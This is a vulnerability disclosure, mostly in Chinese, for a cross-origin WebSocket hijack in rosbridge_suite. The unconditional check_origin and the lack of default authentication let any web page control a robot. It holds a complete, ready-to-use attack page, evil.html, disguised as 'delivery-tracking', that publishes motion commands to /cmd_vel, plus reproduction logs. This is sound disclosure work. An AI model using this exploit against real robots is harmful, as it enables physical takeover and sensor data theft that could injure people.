# rosbridge_suite — cross-origin WebSocket hijack, unauthenticated drive-by robot control (CAN-2026-2045486)

**MITRE CAN:** CAN-2026-2045486
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# CAN-2026-2045486 — rosbridge_server 跨源 WebSocket 劫持（任意网页 drive-by 遥控机器人）

> 目标：RobotWebTools/rosbridge_suite（Open Robotics 社区，ROS 标准桥）
> 类型：CWE-346 Origin Validation Error + 默认无鉴权
> 影响：所有维护分支（ros2/master/humble/iron/jazzy/kilted/ros1），≤1.3.7
> 提交：MITRE CNA-LR **CAN-2026-2045486**（2026-11-26 00:04 提交成功，Reserved 表已消失）
> 厂商通报：2026-11-25 邮件至维护者（Fictionlab bsowa123@gmail.com）+ security@openrobotics.org
> 公开证明：https://github.com/waterhunter2000-svg/vulnerability-reports/issues/15（匿名 200）

## 根因
`rosbridge_server/src/rosbridge_server/websocket_handler.py`：
```python
def check_origin(self, origin: str) -> bool:   # L247，全分支一致
    return True
```
- Tornado 的 WS 默认会拒绝跨源 upgrade，rosbridge 显式放行所有来源，且**无任何配置项**可限制 origin
- 默认无鉴权（rosauth 可选且默认关闭）
→ 受害者浏览器打开任意网页 → 网页直连 `ws://localhost:9090`（跨源放行）→ 完全控制 rosbridge

## 运行时复现（ROS2 Humble，ros-humble-rosbridge-server 默认配置）
1. 容器 `ros:humble-ros-base` + `apt install ros-humble-rosbridge-server` → `ros2 launch rosbridge_server rosbridge_websocket_launch.xml`
2. 攻击页（origin=`http://127.0.0.1:8088`）`evil.html`：连 `ws://localhost:9090`，advertise+publish `/cmd_vel`（Twist x=0.5, z=0.5）
3. 浏览器打开攻击页：
   - 页面日志：`[+] connected ... (cross-origin accepted)`、`published Twist #1..#5`
   - rosbridge 日志：`Client connected. 1 clients total.`
   - `ros2 topic info /cmd_vel` → Publisher count: 1
   - `ros2 topic echo /cmd_vel --once` → 捕获 x=0.5/z=0.5

## 影响
即使 rosbridge 只绑 localhost、机器人处于隔离内网，运营者**访问任意网页**即被 drive-by 接管：发布物理运动指令、调用服务、读取全部话题（传感器/相机/地图数据）。

## 查重
- NVD `rosbridge`：0 条
- 仓库 GHSA：仅 GHSA-gw49-rmg5-6f5f（rosapi params_glob fail-open，2026-08-13，不同问题）
- 仓库 issues：check_origin/origin/hijacking/csrf 均 0 条

## 文件
| 文件 | 说明 |
|---|---|
| evil.html | 攻击页源码 |
| evidence_20261125.txt | 三方日志证据（页面/容器/ROS 图） |
```

## Runtime PoC evidence

```
CVE 候选（未分配）— rosbridge_server Cross-Site WebSocket Hijacking（drive-by 机器人控制）
日期: 2026-11-25
受影响: RobotWebTools/rosbridge_suite 所有分支（ros2/master/humble/iron/jazzy/kilted/ros1）
  - websocket_handler.py L247-248: check_origin() 无条件 return True
  - 默认无鉴权（rosauth 可选且默认关闭）
版本实测: ros2 分支 clone @ 2026-11-25；运行环境 docker ros:humble-ros-base + ros-humble-rosbridge-server

=== 复现三步 ===
1) 受害机: rosbridge_websocket_launch.xml 启动，监听 :9090（默认）
2) 攻击页: http://127.0.0.1:8088/evil.html（攻击者源），页面 JS 连 ws://localhost:9090
3) 浏览器（受害者）打开攻击页后:

攻击页日志（origin=http://127.0.0.1:8088）:
  [+] connected to ws://localhost:9090 (cross-origin accepted)
  [+] published Twist to /cmd_vel #1..#5

rosbridge 日志:
  Rosbridge WebSocket server started on port 9090
  Client connected. 1 clients total.

ROS 图（容器内）:
  $ ros2 topic info /cmd_vel
  Type: geometry_msgs/msg/Twist
  Publisher count: 1          <- 发布者=攻击页面

  $ ros2 topic echo /cmd_vel --once
  linear:  x: 0.5  y: 0.0  z: 0.0
  angular: x: 0.0  y: 0.0  z: 0.5   <- 攻击页写入的速度指令被 ROS 图捕获

=== 影响 ===
- 运营者/工程师用浏览器任意网页即可 drive-by 完全控制 rosbridge:
  发布任意 topic（含 /cmd_vel 物理运动指令）、调用服务、读取全部话题数据
- 即使 rosbridge 只绑定 localhost 或机器人处于隔离网络，访问恶意网页即中招（通过受害者浏览器）
- check_origin 无条件 True 且无任何配置项可限制 origin（launcher 与 handler 均无 origin 配置）

=== 查重 ===
- NVD keywordSearch=rosbridge -> 0 条
- 仓库 GHSA 仅 GHSA-gw49-rmg5-6f5f（params_glob fail-open，2026-08-13，与 origin 无关）
- 仓库 issues 搜索 check_origin/origin/hijacking/csrf -> 0 条
```

## Attack page (evil.html)

```html
<!doctype html><html><body><h1>delivery-tracking</h1><div id=log></div>
<script>
const ws = new WebSocket("ws://localhost:9090");
const log = (m) => { document.getElementById("log").innerHTML += m + "<br>"; };
ws.onopen = () => {
  log("[+] connected to ws://localhost:9090 (cross-origin accepted)");
  ws.send(JSON.stringify({op:"advertise", topic:"/cmd_vel", type:"geometry_msgs/Twist"}));
  let n = 0;
  const t = setInterval(() => {
    ws.send(JSON.stringify({op:"publish", topic:"/cmd_vel",
      msg:{linear:{x:0.5,y:0.0,z:0.0}, angular:{x:0.0,y:0.0,z:0.5}}, seq:n++}));
    log("[+] published Twist to /cmd_vel #" + n);
  }, 1000);
  ws.onclose = () => clearInterval(t);
};
ws.onerror = () => log("[-] error");
</script></body></html>
```
